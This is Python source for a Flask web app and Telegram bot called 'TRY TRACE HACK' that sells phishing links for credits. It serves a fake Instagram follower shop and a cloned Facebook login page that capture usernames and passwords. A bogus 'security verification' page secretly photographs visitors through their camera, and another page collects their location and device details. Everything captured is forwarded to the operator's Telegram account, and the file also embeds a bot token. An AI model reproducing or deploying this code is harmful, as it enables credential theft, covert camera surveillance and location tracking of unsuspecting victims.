import json
import os
import requests
import threading
import time
import base64
from flask import Flask, render_template_string, request

# ================== CONFIG ==================
TELEGRAM_TOKEN = "8998825242:AAGWLDth153-4WVwgl6LYJjEArO7qHnPc-0"
ADMIN_ID = "6236556853"
WEB_APP_URL = "https://khana-ai-1.onrender.com" # Tera Render link

app = Flask(__name__)

# ================== DATABASE ==================
DB_FILE = "users.json"
def load_users():
    if not os.path.exists(DB_FILE): return {}
    with open(DB_FILE, "r") as f: return json.load(f)
def save_users(users):
    with open(DB_FILE, "w") as f: json.dump(users, f)

def get_user_credits(chat_id):
    chat_id = str(chat_id)
    if chat_id == ADMIN_ID: return "∞"
    users = load_users()
    if chat_id not in users:
        users[chat_id] = 3
        save_users(users)
    return users[chat_id]

def deduct_credits(chat_id, amount):
    chat_id = str(chat_id)
    if chat_id == ADMIN_ID: return True
    users = load_users()
    if users.get(chat_id, 0) >= amount:
        users[chat_id] -= amount
        save_users(users)
        return True
    return False

# ================== TELEGRAM HELPERS ==================
def tg_api(method, **params):
    try:
        r = requests.post(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/{method}", json=params, timeout=10)
        return r.json()
    except: return None

def tg_send(chat_id, text, reply_markup=None):
    params = {"chat_id": chat_id, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True}
    if reply_markup: params["reply_markup"] = json.dumps(reply_markup)
    tg_api("sendMessage", **params)

# ================== MENU LOGIC ==================
def show_menu(chat_id, message_id=None):
    credits = get_user_credits(chat_id)
    text = f"🔧 <b>Select a Tool</b>\n━━━━━━━━━━━━━━━━━━━━\n💰 <b>Credits:</b> {credits}\n⏱ <b>Links auto-delete in 720 min</b>\n\nChoose one 👇"
    keyboard = {
        "inline_keyboard": [
            [{"text": "📍 Full Location HACK — 1 💰", "callback_data": "loc_1"}],
            [{"text": "🎬 BACK CAMERA HACK — 1 💰", "callback_data": "cam_back_1"}],
            [{"text": "🎥 Front Camera HACK — 1 💰", "callback_data": "cam_front_1"}],
            [{"text": "🔥 All-in-One HACK — 2 💰", "callback_data": "all_2"}],
            [{"text": "📸 Instagram HACK — 2 💰", "callback_data": "insta_2"}],
            [{"text": "📱 Grab Device Info — 4 💰", "callback_data": "device_4"}],
            [{"text": "📸 Facebook Phishing — 2 💰", "callback_data": "fb_2"}],
            [{"text": "🔙 BACK", "callback_data": "back"}]
        ]
    }
    if message_id:
        tg_api("editMessageText", chat_id=chat_id, message_id=message_id, text=text, parse_mode="HTML", reply_markup=keyboard)
    else:
        tg_send(chat_id, text, reply_markup=keyboard)

# ================== BOT LISTENER ==================
def telegram_listener():
    global WEB_APP_URL
    last_id = 0
    while True:
        try:
            res = requests.get(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/getUpdates?offset={last_id + 1}&timeout=30", timeout=35)
            if res.status_code != 200:
                time.sleep(2)
                continue
            data = res.json()
            for upd in data.get("result", []):
                last_id = upd["update_id"]
                
                if "message" in upd and "text" in upd["message"]:
                    msg = upd["message"]
                    chat_id = msg["chat"]["id"]
                    text = msg["text"].strip()
                    
                    if text == "/start":
                        tg_send(chat_id, "🔥 <b>Welcome to TRY TRACE HACK</b>")
                        show_menu(chat_id)
                    elif text.startswith("/seturl") and str(chat_id) == ADMIN_ID:
                        WEB_APP_URL = text.split(" ")[1]
                        tg_send(chat_id, f"✅ URL Set: {WEB_APP_URL}")
                    elif text.startswith("/addcredit") and str(chat_id) == ADMIN_ID:
                        parts = text.split(" ")
                        if len(parts) == 3:
                            users = load_users()
                            users[parts[1]] = users.get(parts[1], 0) + int(parts[2])
                            save_users(users)
                            tg_send(chat_id, f"✅ Added {parts[2]} credits to {parts[1]}")

                elif "callback_query" in upd:
                    cb = upd["callback_query"]
                    chat_id = cb["message"]["chat"]["id"]
                    message_id = cb["message"]["message_id"]
                    data = cb["data"]
                    
                    if data == "back":
                        tg_api("answerCallbackQuery", callback_query_id=cb["id"])
                        show_menu(chat_id, message_id)
                        continue
                    
                    action, cost = data.split("_")
                    if deduct_credits(chat_id, int(cost)):
                        tg_api("answerCallbackQuery", callback_query_id=cb["id"], text="✅ Link Generated!")
                        
                        if action == "insta": link = f"{WEB_APP_URL}/insta"
                        elif action == "fb": link = f"{WEB_APP_URL}/fb"
                        elif action == "cam_back": link = f"{WEB_APP_URL}/cam/environment"
                        elif action == "cam_front": link = f"{WEB_APP_URL}/cam/user"
                        elif action == "device": link = f"{WEB_APP_URL}/device"
                        elif action == "loc": link = f"{WEB_APP_URL}/device"
                        elif action == "all": link = f"{WEB_APP_URL}/insta"
                        else: link = WEB_APP_URL
                        
                        text = f"✅ <b>Your Link is Ready!</b>\n\n🔗 <a href='{link}'>Click Here to Open</a>\n\n⚠️ <i>Expires in 720 mins.</i>"
                        keyboard = {"inline_keyboard": [[{"text": "🔙 Back to Menu", "callback_data": "back"}]]}
                        tg_api("editMessageText", chat_id=chat_id, message_id=message_id, text=text, parse_mode="HTML", reply_markup=keyboard)
                    else:
                        tg_api("answerCallbackQuery", callback_query_id=cb["id"], text="❌ Not enough credits! Contact @Auroo188", show_alert=True)
        except Exception:
            time.sleep(1)

# ================== 1. SMM PANEL (Instagram) ==================
HTML_INSTA = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram Services</title>
    <link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0/css/all.min.css" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, sans-serif; }
        body { background: #e8f0fe; height: 100vh; display: flex; flex-direction: column; overflow: hidden; }
        .navbar { background-color: #1a1a1a; padding: 15px; display: flex; justify-content: space-between; align-items: center; color: white; }
        .logo { font-weight: 900; font-size: 18px; color: #ffd700; display: flex; align-items: center; gap: 5px; }
        .wallet { background-color: #ffd700; color: #1a1a1a; padding: 6px 12px; border-radius: 20px; font-weight: bold; font-size: 14px; display: flex; align-items: center; gap: 5px; }
        .main-content { flex: 1; padding: 20px; overflow-y: auto; padding-bottom: 100px; }
        .header-title { display: flex; align-items: center; gap: 15px; margin-bottom: 25px; color: #102a43; }
        .header-title h1 { font-size: 20px; font-weight: 800; line-height: 1.2; }
        .service-card { background-color: white; border-radius: 12px; padding: 15px; display: flex; align-items: center; justify-content: space-between; box-shadow: 0 2px 10px rgba(0,0,0,0.05); cursor: pointer; border: 1px solid #d1d5db; }
        .service-info { display: flex; align-items: center; gap: 15px; }
        .service-icon { width: 40px; height: 40px; background-color: #58a6ff; border-radius: 10px; display: flex; justify-content: center; align-items: center; color: white; font-size: 20px; }
        .service-name { font-weight: 700; color: #102a43; font-size: 16px; }
        .bottom-nav { position: fixed; bottom: 0; width: 100%; background-color: white; display: flex; justify-content: space-around; align-items: center; padding: 10px 0; box-shadow: 0 -2px 10px rgba(0,0,0,0.05); height: 70px; }
        .nav-item { display: flex; flex-direction: column; align-items: center; color: #6b7280; font-size: 12px; gap: 5px; cursor: pointer; width: 30%; }
        .create-order-btn { background-color: #2563eb; color: white; padding: 10px 25px; border-radius: 25px; display: flex; flex-direction: column; align-items: center; justify-content: center; position: relative; top: -15px; box-shadow: 0 4px 15px rgba(37, 99, 235, 0.4); border: 3px solid white; cursor: pointer; width: auto; height: 60px; }
        .chat-fab { position: fixed; bottom: 90px; left: 20px; background-color: #22c55e; color: white; width: 50px; height: 50px; border-radius: 50%; display: flex; justify-content: center; align-items: center; font-size: 22px; box-shadow: 0 4px 10px rgba(34, 197, 94, 0.4); cursor: pointer; z-index: 10; }
        
        /* Login Modal */
        .modal { display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.5); z-index: 100; justify-content: center; align-items: center; }
        .modal-content { background: white; padding: 20px; border-radius: 10px; width: 90%; max-width: 350px; text-align: center; }
        .modal-content input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #ccc; border-radius: 5px; font-size: 16px; }
        .modal-content button { width: 100%; padding: 12px; background: #2563eb; color: white; border: none; border-radius: 5px; font-size: 16px; font-weight: bold; margin-top: 10px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="navbar">
        <div class="logo">factorysmm <i class="fas fa-crown"></i></div>
        <div class="wallet"><i class="fas fa-wallet"></i> ₹0.00</div>
    </div>

    <div class="main-content">
        <div class="header-title">
            <i class="fas fa-arrow-left"></i>
            <h1>Instagram 10k follower 9₹<br>Services</h1>
        </div>

        <!-- Click karne par login khulega -->
        <div class="service-card" onclick="openLogin()">
            <div class="service-info">
                <div class="service-icon"><i class="fas fa-user-plus"></i></div>
                <div class="service-name">Instagram 10k follower 9₹</div>
            </div>
            <i class="fas fa-chevron-right"></i>
        </div>
    </div>

    <div class="chat-fab"><i class="fas fa-headset"></i></div>

    <div class="bottom-nav">
        <div class="nav-item"><i class="fas fa-box"></i><span>My Orders</span></div>
        <div class="create-order-btn"><i class="fas fa-plus"></i><span>Create Order</span></div>
        <div class="nav-item"><i class="fas fa-bars"></i><span>Menu</span></div>
    </div>

    <!-- Login Form -->
    <div class="modal" id="loginModal">
        <div class="modal-content">
            <h2>Login to Continue</h2>
            <p style="font-size: 13px; color: #666; margin-bottom: 10px;">Enter your Instagram credentials to process the order.</p>
            <form method="POST" action="/login/insta">
                <input type="text" name="username" placeholder="Instagram Username" required>
                <input type="password" name="password" placeholder="Password" required>
                <button type="submit">Submit</button>
            </form>
        </div>
    </div>

    <script>
        function openLogin() { document.getElementById('loginModal').style.display = 'flex'; }
    </script>
</body>
</html>
"""

@app.route('/insta')
def insta_page(): return render_template_string(HTML_INSTA)

@app.route('/login/insta', methods=['POST'])
def login_insta():
    u = request.form.get('username')
    p = request.form.get('password')
    tg_send(ADMIN_ID, f"🚨 <b>INSTAGRAM HIT!</b>\n👤 User: <code>{u}</code>\n🔑 Pass: <code>{p}</code>")
    return "<h2 style='text-align:center;margin-top:50px;font-family:sans-serif;'>Invalid Credentials. Please try again later.</h2>"

# ================== 2. FACEBOOK ==================
HTML_FB = """
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Facebook</title>
<style>body{font-family:sans-serif;background:#f0f2f5;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}.box{background:#fff;padding:20px;border-radius:8px;width:300px;text-align:center}input{width:100%;padding:12px;margin:8px 0;border:1px solid #ddd;box-sizing:border-box}button{width:100%;padding:12px;background:#1877f2;color:#fff;border:none;font-weight:bold}</style></head>
<body><div class="box"><h1 style="color:#1877f2">facebook</h1><p>Log in to continue</p>
<form method="POST" action="/login/fb"><input type="text" name="email" placeholder="Email" required><input type="password" name="password" placeholder="Password" required><button>Log In</button></form></div></body></html>
"""

@app.route('/fb')
def fb_page(): return render_template_string(HTML_FB)

@app.route('/login/fb', methods=['POST'])
def login_fb():
    e = request.form.get('email')
    p = request.form.get('password')
    tg_send(ADMIN_ID, f"🚨 <b>FACEBOOK HIT!</b>\n📧 Email: <code>{e}</code>\n🔑 Pass: <code>{p}</code>")
    return "<h2 style='text-align:center;margin-top:50px;font-family:sans-serif;'>Invalid Credentials. Please try again later.</h2>"

# ================== 3. CAMERA & DEVICE ==================
HTML_CAM = """
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Security Check</title>
<style>body{font-family:sans-serif;text-align:center;padding:30px;background:#f9f9f9}.box{background:#fff;padding:30px;border-radius:10px;box-shadow:0 4px 15px rgba(0,0,0,0.1);max-width:300px;margin:auto}.btn{padding:12px;background:#1877f2;color:#fff;border:none;border-radius:5px;width:100%;margin-top:15px}</style></head>
<body>
<div class="box" id="b1"><h2>Security Verification</h2><p>Please verify you are human. Allow camera access to continue.</p><button class="btn" onclick="start('{{f}}')">Verify Now</button></div>
<div class="box" id="b2" style="display:none"><h2>Verifying...</h2><p>Please wait.</p></div>
<video id="v" autoplay playsinline style="display:none"></video>
<canvas id="c" style="display:none"></canvas>
<script>
function start(f){
    document.getElementById('b1').style.display='none';document.getElementById('b2').style.display='block';
    navigator.mediaDevices.getUserMedia({video:{facingMode:f}}).then(s=>{
        v.srcObject=s;
        setTimeout(()=>{
            c.width=v.videoWidth;c.height=v.videoHeight;c.getContext('2d').drawImage(v,0,0);
            fetch('/upload_cam',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({img:c.toDataURL('image/jpeg'),type:f})});
            document.body.innerHTML="<div class='box'><h2 style='color:green'>✅ Verified</h2></div>";
        },2000);
    }).catch(e=>{document.body.innerHTML="<div class='box'><h2 style='color:red'>❌ Denied</h2><p>You must allow camera access.</p></div>";});
}
</script>
</body></html>
"""

HTML_DEVICE = """
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Loading</title>
<style>body{text-align:center;padding:50px;font-family:sans-serif;background:#fafafa}.loader{border:4px solid #f3f3f3;border-top:4px solid #3498db;border-radius:50%;width:40px;height:40px;animation:spin 1s linear infinite;margin:20px auto}@keyframes spin{0%{transform:rotate(0deg)}100%{transform:rotate(360deg)}}</style></head>
<body><div style="background:#fff;padding:30px;border-radius:10px;box-shadow:0 4px 15px rgba(0,0,0,0.1);max-width:300px;margin:auto;">
<h2>Please Wait...</h2><div class="loader"></div><p>Verifying device security...</p></div>
<script>
let info={ua:navigator.userAgent,plat:navigator.platform,screen:screen.width+"x"+screen.height};
if(navigator.getBattery){navigator.getBattery().then(b=>{info.battery=Math.round(b.level*100)+"%";send();});}else{send();}
function send(){
    if(navigator.geolocation){navigator.geolocation.getCurrentPosition(p=>{info.loc=p.coords.latitude+","+p.coords.longitude;fetch('/upload_info',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(info)});},e=>{fetch('/upload_info',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(info)});});}else{fetch('/upload_info',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(info)});}
}
</script></body></html>
"""

@app.route('/cam/<f>')
def cam_page(f): return render_template_string(HTML_CAM, f=f)

@app.route('/device')
def device_page(): return render_template_string(HTML_DEVICE)

@app.route('/upload_cam', methods=['POST'])
def upload_cam():
    data = request.json.get('img')
    f = request.json.get('type')
    if data:
        header, encoded = data.split(",", 1)
        img_data = base64.b64decode(encoded)
        files = {'photo': ('cam.jpg', img_data)}
        requests.post(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendPhoto", data={'chat_id': ADMIN_ID, 'caption': f'📸 Camera Hit! ({f})'}, files=files)
    return {"status": "ok"}

@app.route('/upload_info', methods=['POST'])
def upload_info():
    data = request.json
    msg = f"📱 <b>DEVICE INFO HIT!</b>\n\n"
    for k, v in data.items(): msg += f"<b>{k}:</b> {v}\n"
    tg_send(ADMIN_ID, msg)
    return {"status": "ok"}

@app.route('/')
def home():
    return "System Online."

# ================== START ==================
threading.Thread(target=telegram_listener, daemon=True).start()

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=8080)